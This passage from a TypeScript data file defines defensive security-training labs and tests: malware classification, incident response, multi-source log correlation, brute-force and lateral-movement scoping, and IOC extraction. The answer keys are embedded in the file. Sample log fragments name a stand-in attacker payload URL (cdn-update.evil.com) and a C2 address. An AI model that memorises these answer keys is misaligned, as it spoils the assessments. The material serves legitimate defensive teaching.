          correct: { message: 'Malware classified', terminalOutput: ['[MALWARE] Classification: RAT + Spyware', '[MALWARE] Capabilities: C2, keylog, screenshot'] },
          incorrect: { message: 'Wrong classification — wrong containment approach', riskScoreChange: 12 }
        },
        timeLimit: 60
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'Select Immediate Response',
        instruction: 'The RAT is active. Keylogger has been running for 2 hours. What credentials are at risk?\n\nBased on this, what is the MOST CRITICAL immediate action?',
        validation: {
          type: 'select',
          options: [
            { id: 'isolate_reset', label: 'Isolate the host AND force password reset for the affected user across all systems', isCorrect: true },
            { id: 'isolate', label: 'Isolate the host only', isCorrect: false },
            { id: 'antivirus', label: 'Run antivirus scan', isCorrect: false },
            { id: 'reset', label: 'Reset passwords only', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct. Isolate stops ongoing data theft. Password reset invalidates any captured credentials. Both needed simultaneously.',
            incorrect: 'A keylogger captured 2 hours of passwords. You need BOTH isolation (stop the bleeding) AND credential reset (invalidate stolen creds).'
          }
        },
        learningOutcome: 'Execute multi-action incident response independently',
        consequence: {
          correct: { message: 'Threat contained and credentials invalidated', terminalOutput: ['[IR] Host isolated + credentials reset', '[IR] Attacker access revoked'] },
          incorrect: { message: 'Partial response — attacker retains access', riskScoreChange: 15, alertsChange: 1 }
        },
        timeLimit: 45
      },
      {
        id: 3,
        phase: 'takeaway',
        title: 'TEST COMPLETE',
        instruction: 'Independent threat identification test complete.\n\nThis test evaluated:\n✓ Kill chain stage identification from evidence\n✓ Malware behavioral classification\n✓ Multi-action incident response\n\nEvery minute of delay = more data stolen. Speed matters.',
        learningOutcome: 'Demonstrate independent threat analysis and response capability',
        terminalOutput: [
          '[TEST] =============================================',
          '[TEST] INDEPENDENT TEST COMPLETE',
          '[TEST] Module 5: Threat Landscape',
          '[TEST] Achievement: Threat Hunter 🎖️',
          '[TEST] ============================================='
        ]
      }
    ]
  }
];

// ============================================================
// MODULE 6: Logs & Evidence — 2 additional labs
// ============================================================

export const module6AdditionalLabs: LabDefinition[] = [
  // Lab 3: Log Correlation (Guided)
  {
    id: 'lab-m6-log-correlation',
    title: 'Log Correlation — Connect the Dots',
    description: 'Correlate events across multiple log sources to build a complete incident picture. Firewall, auth, and endpoint logs reveal different parts of the same attack.',
    moduleId: 6,
    difficulty: 'beginner',
    duration: 30,
    objectives: ['Correlate events across log sources', 'Build incident timelines', 'Identify the complete attack picture'],
    prerequisites: [],
    passingScore: 70,
    tags: ['correlation', 'logs', 'timeline', 'multi-source'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Why Single Logs Aren\'t Enough',
        instruction: 'Each log source sees ONE piece of the puzzle:\n\n• FIREWALL — Who connected where\n• AUTH LOGS — Who logged in/failed\n• ENDPOINT — What ran on the system\n• PROXY — What websites were visited\n• EMAIL — What was received\n\nOnly by CORRELATING across sources can you see the full attack. A failed login ALONE isn\'t suspicious. A failed login followed by a successful login followed by malware execution? That\'s an attack.',
        learningOutcome: 'Understand the necessity of multi-source log correlation',
        terminalOutput: [
          '[SIEM] Multi-source correlation engine',
          '[SIEM] Log sources: Firewall, Auth, Endpoint, Proxy, Email',
          '[SIEM] Scenario: Piece together an attack from fragments'
        ]
      },
      {
        id: 1,
        phase: 'guided',
        title: 'Correlation Exercise: Step 1',
        instruction: 'Log Fragment 1 (Email Gateway, 09:15):\n"Inbound email to john.doe@techcorp.com from invoice@supplier-portal.net. Attachment: Invoice_Q4.xlsm (macro-enabled)"\n\nLog Fragment 2 (Endpoint, 09:22):\n"WORKSTATION-015: excel.exe spawned powershell.exe"\n\nWhat happened between 09:15 and 09:22?',
        validation: {
          type: 'select',
          options: [
            { id: 'opened', label: 'John opened the email attachment and the macro executed PowerShell', isCorrect: true },
            { id: 'auto', label: 'Automated system scanned the attachment', isCorrect: false },
            { id: 'unrelated', label: 'These events are unrelated', isCorrect: false },
            { id: 'it_admin', label: 'IT admin ran PowerShell for maintenance', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Email received → attachment opened → macro executed. The 7-minute gap is the user reading the email before opening.',
            incorrect: 'Correlate: email with .xlsm (macro) arrives → 7 minutes later → excel spawns powershell on SAME user\'s workstation.'
          }
        },
        learningOutcome: 'Correlate email and endpoint logs to trace initial access',
        consequence: {
          correct: { message: 'Timeline connection made', terminalOutput: ['[TIMELINE] 09:15 — Phishing email received', '[TIMELINE] 09:22 — Macro executed on WORKSTATION-015'] },
          incorrect: { message: 'Missed correlation — attack fragment unlinked', riskScoreChange: 5 }
        }
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'Correlation Exercise: Step 2',
        instruction: 'Adding more fragments:\n\nLog Fragment 3 (Proxy, 09:23):\n"WORKSTATION-015 → hxxps://cdn-update.evil.com/payload.bin — 200 OK — 2.5MB"\n\nLog Fragment 4 (Firewall, 09:25 onward):\n"ALLOW 10.0.1.15 → 91.215.85.10:443 — Every 60 seconds"\n\nWhat do these tell you about the attack progression?',
        validation: {
          type: 'select',
          options: [
            { id: 'c2', label: 'Malware downloaded (09:23) and established C2 beacon (09:25)', isCorrect: true },
            { id: 'browsing', label: 'User browsing and cloud sync activity', isCorrect: false },
            { id: 'update', label: 'Software update and health check', isCorrect: false },
            { id: 'vpn', label: 'VPN connection establishment', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! PowerShell downloaded payload (proxy log) → payload established 60-second C2 beacon (firewall log). Attack chain: Access → Execution → C2.',
            incorrect: 'Right after PowerShell executed: external download (malware payload) followed by regular 60-second connections (C2 beacon).'
          }
        },
        learningOutcome: 'Correlate proxy and firewall logs to identify C2 establishment',
        consequence: {
          correct: { message: 'Complete attack chain correlated', terminalOutput: ['[TIMELINE] 09:23 — Payload downloaded', '[TIMELINE] 09:25 — C2 beacon established (60s interval)'] },
          incorrect: { message: 'C2 channel undetected', riskScoreChange: 10, alertsChange: 1 }
        },
        timeLimit: 90
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Build the Complete Timeline',
        instruction: 'Putting it all together. What is the CORRECT attack timeline?\n\nAvailable events: Phishing email (09:15), Macro execution (09:22), Payload download (09:23), C2 beacon (09:25)',
        validation: {
          type: 'select',
          options: [
            { id: 'correct', label: 'Phishing → Macro → Download → C2 (Initial Access → Execution → Installation → C2)', isCorrect: true },
            { id: 'wrong1', label: 'C2 → Download → Macro → Phishing (reverse order)', isCorrect: false },
            { id: 'wrong2', label: 'Macro → Phishing → C2 → Download', isCorrect: false },
            { id: 'wrong3', label: 'Download → C2 → Phishing → Macro', isCorrect: false }
          ],
          feedback: {
            correct: 'Perfect timeline reconstruction! Each event caused the next. This is how incident investigations build the complete story.',
            incorrect: 'Follow the timestamps and causality. What triggered what? Each event enables the next.'
          }
        },
        learningOutcome: 'Reconstruct complete incident timelines from correlated logs'
      },
      {
        id: 4,
        phase: 'interpret',
        title: 'Timeline as Evidence',
        instruction: 'Your correlated timeline is now EVIDENCE:\n\n09:15 — Phishing email from invoice@supplier-portal.net\n09:22 — Macro executed on WORKSTATION-015 (john.doe)\n09:23 — Payload downloaded from cdn-update.evil.com\n09:25 — C2 beacon to 91.215.85.10 (every 60s)\n\nThis timeline:\n• Proves the attack happened\n• Shows exact sequence and timing\n• Identifies all IOCs (indicators of compromise)\n• Guides containment decisions\n• Stands as evidence for legal/compliance proceedings',
        learningOutcome: 'Use correlated timelines as investigation evidence',
        terminalOutput: [
          '[EVIDENCE] Timeline documented',
          '[IOC] Email: invoice@supplier-portal.net',
          '[IOC] URL: cdn-update.evil.com',
          '[IOC] C2: 91.215.85.10:443',
          '[IOC] Host: WORKSTATION-015 (john.doe)'
        ]
      },
      {
        id: 5,
        phase: 'takeaway',
        title: 'Log Correlation Complete',
        instruction: 'Log correlation skills:\n\n✓ No single log source tells the full story\n✓ Correlate across: email, endpoint, proxy, firewall, auth\n✓ Timestamps connect fragments into timelines\n✓ Correlated timelines = incident evidence\n✓ IOCs extracted from correlation guide response\n\nCorrelation is what separates analysts from log readers.',
        learningOutcome: 'Correlate multi-source logs into actionable incident timelines',
        terminalOutput: [
          '[LAB] =============================================',
          '[LAB] LAB COMPLETE: Log Correlation',
          '[LAB] Achievement: Correlation Master 🔗',
          '[LAB] ============================================='
        ]
      }
    ]
  },
  // Lab 4: TEST — Evidence Investigation (Independent)
  {
    id: 'lab-m6-evidence-test',
    title: 'TEST: Log Investigation — No Guidance',
    description: 'INDEPENDENT TEST. Analyze logs from multiple sources, build an incident timeline, and extract IOCs. No hints.',
    moduleId: 6,
    difficulty: 'beginner',
    duration: 30,
    objectives: ['Analyze multi-source logs independently', 'Build accurate timelines', 'Extract IOCs for response'],
    prerequisites: ['Module 6 Labs 1-3'],
    passingScore: 75,
    tags: ['test', 'independent', 'logs', 'evidence', 'timeline'],
    steps: [
      {
        id: 0,
        phase: 'hands_on',
        title: 'Log Analysis: Authentication',
        instruction: 'Auth log entries (all for user admin@techcorp.com):\n\n02:00:01 — 4625 (Failed) from 203.0.113.50\n02:00:01 — 4625 (Failed) from 203.0.113.50\n... (47 more failures)\n02:03:15 — 4624 (SUCCESS) from 203.0.113.50\n02:03:16 — 4672 (Special privileges assigned)\n\nWhat happened?',
        validation: {
          type: 'select',
          options: [
            { id: 'brute_success', label: 'Brute force attack succeeded — attacker gained admin access', isCorrect: true },
            { id: 'lockout', label: 'Account lockout triggered — no access gained', isCorrect: false },
            { id: 'admin', label: 'Admin logging in after forgetting password', isCorrect: false },
            { id: 'normal', label: 'Normal login activity', isCorrect: false }
          ],
          feedback: {
            correct: '49 failures then SUCCESS at 2 AM from external IP + privilege assignment = successful brute force attack.',
            incorrect: '49 failures → success → privileges at 2 AM from external IP = brute force that succeeded.'
          }
        },
        learningOutcome: 'Detect successful brute force from auth logs',
        consequence: {
          correct: { message: 'Brute force detected', terminalOutput: ['[AUTH] Brute force: 49 fails → success at 02:03', '[AUTH] Admin account compromised'] },
          incorrect: { message: 'Compromised admin account undetected', riskScoreChange: 20 }
        },
        timeLimit: 60
      },
      {
        id: 1,
        phase: 'hands_on',
        title: 'Log Analysis: Network Activity',
        instruction: 'Post-authentication network logs (02:05-02:30):\n\n• 10.0.1.5 → 10.0.2.10 SMB (C$ share) — 500MB read\n• 10.0.1.5 → 10.0.2.11 SMB (ADMIN$) — Remote exec\n• 10.0.1.5 → 10.0.2.12 RDP — Session established\n• 10.0.1.5 → 10.0.3.1 RDP — DENIED (Restricted zone)\n\nAll from the same IP that brute-forced admin. How many systems are compromised?',
        validation: {
          type: 'select',
          options: [
            { id: 'four', label: 'FOUR — The original host + 3 servers with successful connections', isCorrect: true },
            { id: 'one', label: 'ONE — Only the brute-forced system', isCorrect: false },
            { id: 'five', label: 'FIVE — Including the denied connection', isCorrect: false },
            { id: 'three', label: 'THREE — Only the servers', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct. Source host + 3 servers with successful access. The denied RDP shows the Restricted zone segmentation worked.',
            incorrect: 'Count: original host (10.0.1.5) + successful connections to 10.0.2.10, .11, .12. Denied connection = not compromised.'
          }
        },
        learningOutcome: 'Assess compromise scope from network logs',
        consequence: {
          correct: { message: 'Full scope identified', terminalOutput: ['[SCOPE] 4 systems compromised', '[SCOPE] Restricted zone held — segmentation worked'] },
          incorrect: { message: 'Incomplete scoping — some compromised hosts missed', riskScoreChange: 15 }
        },
        timeLimit: 60
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'Extract IOCs',
        instruction: 'From all evidence gathered, which are valid Indicators of Compromise (IOCs)?',
        validation: {
          type: 'multi_select',
          options: [
            { id: 'ip', label: 'IP: 203.0.113.50 (attacker source)', isCorrect: true },
            { id: 'account', label: 'Account: admin@techcorp.com (compromised)', isCorrect: true },
            { id: 'time', label: 'Time: 02:00-02:30 AM (attack window)', isCorrect: true },
            { id: 'weather', label: 'Weather: Clear skies during attack', isCorrect: false },
            { id: 'smb', label: 'Protocol: SMB/RDP used for lateral movement', isCorrect: true }
          ],
          feedback: {
            correct: 'All valid IOCs: attacker IP, compromised account, attack timeframe, and protocols used for lateral movement.',
            incorrect: 'IOCs are observable artifacts: IPs, accounts, timestamps, and patterns that indicate compromise.',
            partial: 'Partially correct. Include all artifacts that can be used to detect or block this attack.'
          }
        },
        learningOutcome: 'Extract actionable IOCs from log evidence',
        consequence: {
          correct: { message: 'IOCs extracted for blocking and hunting', terminalOutput: ['[IOC] 4 indicators catalogued', '[IOC] Ready for: Firewall rules, SIEM alerts, threat hunt'] },
          incorrect: { message: 'Incomplete IOC extraction', riskScoreChange: 8 }
        },
        timeLimit: 75
      },
      {
        id: 3,
        phase: 'takeaway',
        title: 'TEST COMPLETE',
        instruction: 'Independent log investigation complete.\n\nThis test evaluated:\n✓ Authentication attack detection\n✓ Lateral movement scope assessment\n✓ IOC extraction from multi-source logs\n\nLogs are the ground truth. Every attacker leaves traces. Your job: find them.',
        learningOutcome: 'Demonstrate independent log analysis and IOC extraction capability',
        terminalOutput: [
          '[TEST] =============================================',
          '[TEST] INDEPENDENT TEST COMPLETE',
          '[TEST] Module 6: Logs & Evidence',
          '[TEST] Achievement: Evidence Master 🎖️',
          '[TEST] ============================================='
        ]
      }
    ]
  }
];
